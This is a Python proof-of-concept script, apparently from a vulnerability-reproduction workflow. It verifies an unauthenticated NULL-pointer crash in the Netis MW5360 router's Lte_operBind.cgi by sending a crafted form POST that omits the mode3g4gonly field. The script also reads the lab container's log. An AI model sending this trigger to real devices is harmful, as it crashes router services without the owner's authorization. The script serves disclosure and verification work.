#!/usr/bin/env python3
"""VULN-mw5360-91-nullderef-lteoperbind - Netis MW5360 V1.0.1.7563 Lte_operBind.cgi
missing-field NULL pointer dereference (CWE-476).

`/cgi-bin/Lte_operBind.cgi` is dispatched to handler `Lte_operBind` (0x41bd7c) with flags == 2 in
IGD_CGI_FUN_MAP (index 9), i.e. reachable before any login check.

Static data flow (netis.cgi.mips, MIPS32-LE):

    0041bdc8..0041be1c  get_form_value(params, X) for X in
                          "usb3gOperManual" (0x428b50) -> $fp+0x28
                          "usb3gplmn"       (0x428b60) -> $fp+0x24
                          "mode3g4gonly"    (0x428b6c) -> $fp+0x2c
                          "oper_mode"       (0x428b7c) -> $fp+0x3c
    0041be28..0041be50  if usb3gplmn == NULL: printf("[\"%d\"]", 1) -> ["1"]; return
    0041be74..0041be90  strlen(oper_mode); parse(oper_mode, len)   ; non-digit -> ["1"]; return
    0041beec            lw   $a0, 0x2c($fp)      ; mode3g4gonly -- still NULL when it was not sent
    0041bef0            jal  0x42a470 (strlen)   ; strlen(NULL) -> SIGSEGV

get_form_value (0x407728) returns NULL when the named field is absent from the request.  The
handler checks only usb3gplmn for NULL, then calls strlen() on the oper_mode / mode3g4gonly /
usb3gOperManual pointers without a NULL check.  Sending usb3gplmn=1&oper_mode=1 (valid digit
oper_mode, mode3g4gonly omitted) reaches strlen(NULL) and the binary's SIGSEGV handler
(segv_handler, 0x4071d0) writes one line to /var/log/boa.log:

    ./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]

and the CGI child dies mid-request (HTTP 200, empty body); boa itself stays up.

Checks (all must hold for PASS):
  1. baseline: /var/log/boa.log carries no segv_handler line;
  2. unauthenticated context: skk_get.cgi?app=routerState reports login_flag=0 (no Cookie sent);
  3. control: POST Lte_operBind.cgi oper_mode=1 (usb3gplmn absent) -> HTTP 200 ["1"],
     no new segv line (the explicit usb3gplmn NULL guard fires);
  4. control: POST Lte_operBind.cgi usb3gplmn=1&oper_mode=abc -> HTTP 200 ["1"], no new segv
     line (digit validator parse() rejects the non-numeric oper_mode before reaching strlen);
  5. trigger: POST Lte_operBind.cgi usb3gplmn=1&oper_mode=1 (mode3g4gonly absent) -> HTTP 200
     empty body and boa.log gains exactly one
     `./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]` line;
  6. after: /login.html still answers 200 (boa alive; only the CGI child died).

The boa.log observation is done through `docker exec` in the lab container (the image only
publishes 80/tcp); that helper is lab-specific and documented in the report.

Usage:
    python3 poc/vuln-mw5360-91-nullderef-lteoperbind.py --target http://127.0.0.1:56660
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-91-nullderef-lteoperbind.py --target 127.0.0.1 --port 56660
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TARGET_CGI = "/cgi-bin/Lte_operBind.cgi"
SEGV_MARK = "segv_handler"
SEGV_LINE = "./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def segv_lines(container):
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if SEGV_MARK in l]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()
    form_hdr = {"Content-Type": "application/x-www-form-urlencoded"}

    # --- 1. baseline: no segv_handler line in boa.log -------------------------
    before = segv_lines(container)
    checks.add("baseline: boa.log has no segv_handler line", len(before) == 0,
               "segv_lines=%d" % len(before))

    # --- 2. unauthenticated context ------------------------------------------
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # --- 3. control: usb3gplmn absent -> explicit NULL guard -> ["1"] --------
    st_c1, body_c1 = http_request(base + TARGET_CGI, method="POST", data=b"oper_mode=1",
                                  headers=form_hdr)
    after_c1 = segv_lines(container)
    checks.add('control: POST Lte_operBind.cgi oper_mode=1 (usb3gplmn absent) -> ["1"], no segv',
               st_c1 == 200 and body_c1.strip() == '["1"]' and len(after_c1) == len(before),
               "HTTP %d body=%r segv_lines=%d" % (st_c1, body_c1.strip()[:40], len(after_c1)))

    # --- 4. control: non-numeric oper_mode -> parse() rejects -> ["1"] ------
    st_c2, body_c2 = http_request(base + TARGET_CGI, method="POST",
                                  data=b"usb3gplmn=1&oper_mode=abc",
                                  headers=form_hdr)
    after_c2 = segv_lines(container)
    checks.add('control: POST usb3gplmn=1&oper_mode=abc (non-digit) -> ["1"], no segv',
               st_c2 == 200 and body_c2.strip() == '["1"]' and len(after_c2) == len(after_c1),
               "HTTP %d body=%r segv_lines=%d" % (st_c2, body_c2.strip()[:40], len(after_c2)))

    # --- 5. trigger: usb3gplmn=1&oper_mode=1, mode3g4gonly absent -> strlen(NULL) ---
    st_t, body_t = http_request(base + TARGET_CGI, method="POST",
                                data=b"usb3gplmn=1&oper_mode=1", headers=form_hdr)
    after = segv_lines(container)
    new = after[len(after_c2):]
    hits = [l for l in new if l == SEGV_LINE]
    print("trigger POST %s usb3gplmn=1&oper_mode=1 -> HTTP %s body=%r new_segv=%r" %
          (TARGET_CGI, st_t, body_t[:40], new))
    checks.add("trigger: POST Lte_operBind.cgi usb3gplmn=1&oper_mode=1 returns HTTP 200 empty body",
               st_t == 200 and body_t.strip() == "", "HTTP %s body=%r" % (st_t, body_t[:40]))
    checks.add("trigger: boa.log gains one %s line" % SEGV_LINE,
               len(hits) == 1 and len(after) == len(after_c2) + 1,
               "segv_lines %d->%d new=%r" % (len(after_c2), len(after), new))

    # --- 6. boa itself stays alive -------------------------------------------
    st_a, _ = http_request(base + "/login.html")
    checks.add("after: /login.html still answers 200 (boa alive)", st_a == 200, "HTTP %d" % st_a)

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/Lte_operBind.cgi usb3gplmn=1&oper_mode=1 (mode3g4gonly "
          "absent) -> HTTP %s empty body and boa.log gained %r (segv lines %d->%d); controls: "
          "oper_mode=1 (usb3gplmn absent) -> %s, oper_mode=abc -> %s (no segv); login_flag=%s; "
          "boa alive after (login.html HTTP %d)"
          % (st_t, hits[0] if hits else None, len(after_c2), len(after),
             body_c1.strip()[:16], body_c2.strip()[:16], lf, st_a))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
